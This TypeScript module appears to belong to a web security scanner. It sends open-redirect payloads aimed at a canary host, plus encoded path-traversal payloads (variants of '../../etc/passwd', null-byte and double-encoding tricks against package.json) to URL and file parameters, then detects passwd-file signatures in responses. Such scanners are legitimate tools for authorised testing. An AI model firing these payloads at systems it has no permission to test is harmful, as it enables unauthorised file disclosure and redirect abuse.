import { writeArtifact, writeJson } from "../core/artifacts.js";
import { softBaseline } from "../core/baseline.js";
import { request } from "../core/http.js";
import { judge } from "../core/verdict.js";

/** Open redirect + path traversal surface: redirect parameter differential
 *  (Location header analysis, scheme/host escape) + traversal encoding
 *  variants against URL/file params (observability = response differential
 *  + error signatures, no outbound callback dependency). */

export interface RtInput {
  readonly baseUrl: string;
  /** candidate parameter names (from param mining); default common redirect params */
  readonly params?: readonly string[];
  /** path-based traversal: append encodings directly to the URL path (…/ftp/file→…/ftp/<payload>) */
  readonly pathTraversal?: boolean;
  readonly outputRoot: string;
  readonly cookie?: string;
  readonly headers?: Record<string, string>;
  readonly proxy?: string;
  readonly timeoutMs?: number;
}
export interface RedirectCase {
  readonly url: string;
  readonly param: string;
  readonly payload: string;
  readonly status: number;
  readonly location?: string;
  readonly verdict: "redirects-external" | "redirects-internal" | "no-redirect" | "error";
}
export interface TraversalCase {
  readonly url: string;
  readonly param: string;
  readonly encoding: string;
  readonly payload: string;
  readonly status: number;
  readonly length: number;
  readonly etcdLike: boolean;
}
export interface RtResult {
  readonly redirectProbed: number;
  readonly redirectFindings: RedirectCase[];
  readonly traversalProbed: number;
  readonly traversalFindings: TraversalCase[];
  readonly redirectCases: RedirectCase[];
  readonly traversalCases: TraversalCase[];
  readonly artifacts: { path: string; bytes: number }[];
}

const REDIRECT_PARAMS = ["url", "redirect", "redirect_uri", "redirect_url", "return", "returnUrl", "returnTo", "return_to", "next", "continue", "dest", "destination", "goto", "gotoUrl", "target", "rurl", "forward", "callback", "callbackUrl", "out", "link", "u", "window", "windowName", "data", "reference", "site", "html", "val", "validate", "domain", "callback", "file", "dir", "path"];
const CANARY_HOST = "redirect-probe.example";
/** Content signatures of a successful file read (passwd rows, package manifests, env shebangs). Module rule. */
const FILE_CONTENT = /root:[x*!]?:0:0:|daemon:.*:\/usr\/sbin\/nolist|bin:.*:\/bin\/|www-data:|"dependencies"|"main":|"scripts"|Congratulations[^<]{0,40}(?:egg|challenge)|"#!\/usr\/bin\/env/i;

export const probeRedirectTraversal = async (input: RtInput): Promise<RtResult> => {
  const params = input.params ?? REDIRECT_PARAMS;
  const external = `https://${CANARY_HOST}/x`;
  const redirectPayloads = [
    { name: "absolute", value: external },
    { name: "protocol-relative", value: `//${CANARY_HOST}/x` },
    { name: "scheme-bypass", value: `https:${CANARY_HOST}` },
    { name: "at-sign", value: `https://trusted.example@${CANARY_HOST}/x` },
    { name: "whitespace", value: ` ${external}` },
    { name: "tab-newline", value: `\t\n${external}` },
    { name: "backslash", value: `https:\\\\${CANARY_HOST}` },
    { name: "percent-double-slash", value: `https:%2f%2f${CANARY_HOST}` },
    { name: "subdomain", value: `https://trusted.${CANARY_HOST}` },
    { name: "fragment", value: `https://trusted.example/redirect#${external}` },
  ];
  const traversalEncodings = [
    { name: "plain", value: "../../etc/passwd" },
    { name: "double", value: "....//....//etc/passwd" },
    { name: "url-encoded", value: "%2e%2e%2f%2e%2e%2fetc%2fpasswd" },
    { name: "double-encoded", value: "%252e%252e%252f%252e%252e%252fetc%252fpasswd" },
    { name: "utf8-overlong", value: "%c0%ae%c0%ae%2fetc%2fpasswd" },
    { name: "null-byte", value: "../../etc/passwd%00.png" },
    { name: "semi-null", value: ";../../etc/passwd" },
    { name: "null-suffix-md", value: "package.json%2500.md" },
    { name: "null-suffix-pdf", value: "package.json%2500.pdf" },
    { name: "null-suffix-direct", value: "eastere.gg%2500.md" },
    { name: "dot-bak", value: "package.json.bak" },
    { name: "encoded-dot", value: "package%2Ejson" },
    { name: "double-null", value: "package.json%252500.md" },
  ];
  const opts = { headers: input.headers, proxy: input.proxy, timeoutMs: input.timeoutMs ?? 15000, identity: { kind: "cookie", value: input.cookie } as const };
  const redirectCases: RedirectCase[] = [];
  const redirectFindings: RedirectCase[] = [];
  const traversalCases: TraversalCase[] = [];
  const traversalFindings: TraversalCase[] = [];
  for (const p of params) {
    for (const pl of redirectPayloads) {
      const u = new URL(input.baseUrl);
      u.searchParams.set(p, pl.value);
      let rc: RedirectCase;
      try {
        const r = await request(u.toString(), opts);
        const loc = r.headers["location"] ?? r.headers["Location"];
        if (r.status >= 300 && r.status < 400 && loc) {
          let verdict: RedirectCase["verdict"] = "redirects-internal";
          try { const lu = new URL(loc, input.baseUrl); if (lu.hostname === CANARY_HOST) verdict = "redirects-external"; } catch { verdict = "error"; }
          rc = { url: u.toString().slice(0, 180), param: p, payload: pl.value, status: r.status, location: loc.slice(0, 180), verdict };
        } else rc = { url: u.toString().slice(0, 180), param: p, payload: pl.value, status: r.status, verdict: r.status === 0 ? "error" : "no-redirect" };
      } catch { rc = { url: u.toString().slice(0, 180), param: p, payload: pl.value, status: 0, verdict: "error" }; }
      redirectCases.push(rc);
      if (rc.verdict === "redirects-external") redirectFindings.push(rc);
    }
  }
  // traversal: 只对 path/file/doc 类参数
  const travParams = (input.params ?? []).filter(p => /path|file|doc|dir|page|template|include|load|view|name|lang/i.test(p));
  const travTargets: { param: string; make: (enc: string) => string }[] = [];
  if (input.pathTraversal === true) {
    travTargets.push({ param: "(path)", make: enc => input.baseUrl.replace(/\/$/, "") + "/" + enc });
  }
  for (const p of travParams.length > 0 ? travParams : ["file", "path", "doc"]) travTargets.push({ param: p, make: enc => { const u = new URL(input.baseUrl); u.searchParams.set(p, enc); return u.toString(); } });
  // soft-404 校准 (core/baseline + core/verdict): 先判定响应是不是"内容"(非错误页/登录墙/SPA壳/校准出的 fallback),
  // 文件特征只在内容上计数。取代原先"出现频率最高的长度 = fallback"的投票。
  const soft = await softBaseline(input.baseUrl, { proxy: input.proxy, timeoutMs: input.timeoutMs ?? 15000, headers: input.headers, identity: opts.identity });
  for (const t of travTargets) {
    for (const enc of traversalEncodings) {
      const u = t.make(enc.value);
      try {
        const r = await request(u, opts);
        const j = judge({ soft }, { ...r, url: u }, { requestedPath: new URL(input.baseUrl).pathname });
        const etcdLike = j.kind === "hit" && FILE_CONTENT.test(r.body);
        const tc: TraversalCase = { url: u.slice(0, 180), param: t.param, encoding: enc.name, payload: enc.value, status: r.status, length: r.bytes, etcdLike };
        traversalCases.push(tc);
        if (etcdLike) traversalFindings.push(tc);
      } catch { /* network */ }
    }
  }
  const artifacts = [
    await writeJson(input.outputRoot, "redirect_cases.json", redirectCases),
    await writeJson(input.outputRoot, "traversal_cases.json", { fallbackLength: soft?.bytes ?? null, probed: traversalCases.length, effective: traversalFindings.length, cases: traversalCases }),
    await writeArtifact(input.outputRoot, "redirect_traversal_findings.md", [
      "# Open redirect / path traversal",
      "",
      "## Open redirects",
      ...redirectFindings.map(f => `- **${f.param}** [${f.payload}] → ${f.status} Location: ${f.location}`),
      "",
      "## Traversal hits",
      ...traversalFindings.map(f => `- **${f.param}** [${f.encoding}] ${f.status} — /etc/passwd 内容特征命中`),
    ].join("\n")),
  ];
  return { redirectProbed: redirectCases.length, redirectFindings, traversalProbed: traversalCases.length, traversalFindings, redirectCases, traversalCases, artifacts };
};
